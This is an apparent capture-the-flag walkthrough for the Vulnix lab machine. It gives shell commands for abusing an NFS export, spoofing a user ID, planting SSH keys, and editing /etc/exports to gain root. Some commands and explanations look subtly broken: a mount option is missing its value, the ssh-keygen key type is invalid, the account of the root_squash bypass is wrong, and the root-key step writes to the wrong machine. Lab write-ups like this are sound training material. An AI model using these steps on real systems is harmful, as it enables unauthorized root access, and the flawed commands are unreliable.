################################################################################
# Vulnix NFS-Based Privilege Escalation Walkthrough
# 
# Objective: To capture the Trophy.txt flag on the system through the NFS 
# mounted remotely.
#
# References:
# - https://medium.com/@mr.tripathy/hacklab-vulnix-vulnhub-08892493c24d
# - https://medium.com/@ivandano77/vulnix-writeup-vulnhub-intermediate-machine-2a7ddb0cb4c5
################################################################################

################################################################################
# STAGE 1: Accessing the remote NFS mount running on Port 2049
################################################################################

# ============================================================================
# STEP 1: Identify open ports running on the system
# ============================================================================
# Running a scan to identify open ports running on the system
# Findings:
#   - Port 22: OpenSSH 5.9 running
#   - Port 111: specifies rpc bind
#   - Port 2049: active with NFS
#
nmap -A -T4 -p- <Target_IP>


# ============================================================================
# STEP 2: Exploit the NFS mounted on Port 2049
# ============================================================================
# Display the NFS mount information
# Access to the NFS is through user 'Vulnix' and is set by default to '/home/vulnix *'
#
showmount -e <target_ip>

# Create a new directory and mount the NFS to it
sudo mount -t nfs -o <target_ip>:/home/vulnix /tmp/vulnix_nfs


# ============================================================================
# STEP 3: Handle Permission Denied Error due to root_squash
# ============================================================================
# Once mounted, accessing the folders within comes up with a Permission denied error
# This is due to the 'root_squash' feature:
#   - Prevents root users on a client machine from accessing files on the NFS server as root
#   - UID is mapped to a non-privileged UID on the server
#   - The value is assigned as 'nobody'
#
# Note: No commands needed for this step - just understanding the issue


# ============================================================================
# STEP 4: Override root_squash by specifying NFS version 3
# ============================================================================
# Solution: Specify version number as 3, which defaults the UID to 2008
# Unmount and remount the NFS with new parameters
#
sudo umount /tmp/vulnix_nfs
sudo mount -t nfs -o rw,vers=3 <target_ip>:/home/vulnix /tmp/vulnix_nfs

# Create a new user with the UID as 2008
sudo adduser -u 2008 vulnix

# Switch users on the terminal to the new user 'vulnix'
su - vulnix

# Now you can navigate the file system with read and write permissions


################################################################################
# STAGE 2: Connect to the NFS server as the newly added user
################################################################################

# ============================================================================
# STEP 1: Establish SSH connection setup with key-based authentication
# ============================================================================
# Create a '.ssh' directory and an 'authorized_keys' file
# Add the RSA public key of the attack box to the list of Authorized keys

# Generate ssh-rsa keys (Public and Private)
ssh-keygen -t ssh-rsa

# This creates the 'id_rsa' and 'id_rsa.pub' files
# Copy the public key into the 'authorized_keys' folder
echo "<Public_key_Long_string>" > ~/.ssh/authorized_keys


# ============================================================================
# STEP 2: Login as vulnix user and escalate privileges
# ============================================================================
# Login through SSH as user 'vulnix' (UID= 2008)
ssh -o 'PubkeyAcceptedKeyTypes +ssh-rsa' -i ~/.ssh/id_rsa vulnix@<target_ip>

# Check sudo privileges - find that vulnix has access to '/etc/exports' through sudoedit
sudo -l

# Edit the '/etc/exports' file using sudoedit
sudoedit /etc/exports
# Add the following line to the file:
#   /root (rw,no_root_squash)
# This makes it possible to access files in the /root directory


# ============================================================================
# STEP 3: Mount the /root directory via NFS
# ============================================================================
# Create a new directory to mount the NFS with the new path
mkdir -p ~/Vulnix/vul_root

# Mount the NFS with the path specified as '/root'
sudo mount -t nfs -o rw,vers=3 <TargetIP>:/root ~/Vulnix/vul_root

# Switch to root user
sudo su


# ============================================================================
# STEP 4: Establish SSH connection as root user
# ============================================================================
# Setup SSH key authentication for root user
mkdir -p ~/.ssh && ssh-keygen -t ssh-rsa

# Copy the public key to authorized_keys
echo "<Root_Public_key_Long_string>" >> ~/.ssh/authorized_keys

# SSH into the file system as root
ssh -o 'PubkeyAcceptedKeyTypes +ssh-rsa' -i ~/.ssh/id_rsa root@<target_IP>

# You can now access the /root directory and capture the Trophy.txt flag
cat /root/Trophy.txt
